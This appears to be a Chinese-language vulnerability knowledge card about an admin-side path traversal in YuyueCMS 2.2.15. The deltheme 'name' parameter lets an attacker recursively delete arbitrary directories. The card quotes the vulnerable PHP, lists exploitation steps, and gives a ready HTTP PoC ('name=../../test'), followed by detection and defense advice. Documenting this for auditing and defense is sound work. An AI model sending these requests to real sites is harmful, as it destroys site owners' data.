---
id: web-generic-file-inclusion-yuyuecms-deltheme-name-traversal-directory-delete
title: 鱼跃CMS 后台 deltheme 的 name 参数直拼 public/theme/ 后递归删除：../ 穿越删除任意目录
type: scenario
domain: web
path: web/generic/file-inclusion
technique: yuyuecms-deltheme-name-traversal-recursive-delete
aliases:
- 鱼跃CMS 任意目录删除
- YuyueCMS deltheme 路径穿越
- deleteFolder/delFolder 递归删除
- deltheme name 穿越
tags:
- php
- cms
- yuyuecms
- path-traversal
- arbitrary-directory-delete
- file-delete
- backend
- code-audit
cve: []
severity: medium
confidence: high
status: draft
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: 鱼跃CMS 2.2.15（原文测试版本）
---

## 一句话结论

鱼跃CMS 后台主题管理的 `deltheme()` 把 POST 参数 `name` 直接拼成 `ROOT_PATH/public/theme/<name>`，只做 `is_dir` 判断就调用 `deleteFolder()`→`delFolder()` 递归 `unlink`/`rmdir`，全程不过滤 `../`；提交 `name=../../test` 即可穿过 theme 目录删除站点根下任意目录及其内容。

## 原理

- **sink 代码**（后台控制器）：
  ```php
  public function deltheme()
  {
      if(Catfish::isPost())
      {
          $theme = trim(Catfish::getPost('name'));
          $themePath = ROOT_PATH.'public'.DS.'theme'.DS.$theme;
          if(is_dir($themePath)){
              $this->deleteFolder($themePath);
          }
          echo 'ok';
          exit();
      }
  }
  ```
  `name` 仅 `trim`，没有任何 `basename`、正则或 `realpath` 前缀校验。
- **递归删除实现**：`deleteFolder($folder)` 转调 `delFolder($folder)`；`delFolder` 先 `scandir`，对每个非 `.`/`..` 条目：是目录则递归 `delFolder` 后 `@rmdir`，否则 `@unlink`，文件夹本身最后也被 `@rmdir`。即删除是递归且无路径限制的。
- **穿越成立的原因**：`public/theme/<name>` 中的 `..` 由文件系统解析，`name=../../test` 得到 `ROOT_PATH/public/theme/../../test`，归一化后即 `ROOT_PATH/test`，与后台新建的 test 根目录一致（原文先手工创建 test 目录再删除验证）。
- **鉴权与令牌**：与同 CMS 其他后台方法一致，`Catfish::isPost()` 要求携带 `verification`（登录响应 HTML 隐藏字段中的固定值），需管理员会话。

## 触发条件

- 持有后台管理员会话，并能从登录响应中取得 `verification` 固定值。
- 目标路径存在且 Web 进程对其有删除权限（`is_dir` 通过才会进入删除）。
- 危害面：可删除配置文件、安装锁、缓存/数据目录等，导致业务异常或迫使重装（重装流程可能引入新攻击面）；原文仅以新建 test 目录演示。

## 利用步骤

1. 登录后台（/admin/index/index.html），从响应 HTML 提取隐藏字段 `id="verification"` 的值。
2. 向主题删除接口 POST：`verification=<值>&name=../../test`（`../` 如被前端或代理处理需 URL 编码）。
3. 服务端拼出 `ROOT_PATH/test`，`is_dir` 通过后递归删除，响应 `ok`。
4. 可调整 `../` 层级与目标名删除站点根内外、Web 进程可删的任意目录。

## PoC

```http
POST /yuyuecms_2.2.15/admin/index/deltheme.html HTTP/1.1
Host: <target>
Cookie: <后台会话>
Content-Type: application/x-www-form-urlencoded

verification=<登录页 HTML 中 verification 隐藏字段的值>&name=../../test
```

原文实测：根目录创建 `test` 文件夹后发送上述请求，响应 `ok`，目录被删除。

## 变体与关联

- 同类「后台删除函数路径穿越递归删除」：[[web-generic-file-inclusion-clearcache-array-item-traversal-deldir]]（clearCache[] 元素穿越后 delFile 递归删除）、[[web-generic-file-inclusion-baijiacms-file-delete-path-traversal-unlink]]（file_delete 相对路径直拼 unlink）；本卡区别在 sink 是 `deltheme` 的 `name` 参数与 `public/theme/` 前缀。
- 关联：同 CMS 的后台插件/主题 ZIP 上传 getshell 见 [[web-generic-file-upload-yuyuecms-plugin-theme-zip-unzip-webshell]]。
- 变体：删除范围受 Web 进程权限约束；对符号链接的处理原文未测试。

## 检测与防御

- 对 `name` 做白名单（如 `^[A-Za-z0-9_-]+$`）或 `realpath` 后校验前缀必须位于 `public/theme/` 之内，禁止 `..`、路径分隔符与空字节。
- 删除操作加二次确认与操作审计；Web 进程降权，避免对站点根及敏感目录有写/删权限。
- 检测：后台请求 `deltheme` 的 `name` 含 `../`、斜杠或 URL 编码的 `%2e%2e`；短时间大量文件删除行为；`ok` 响应后对应目录消失的审计关联。
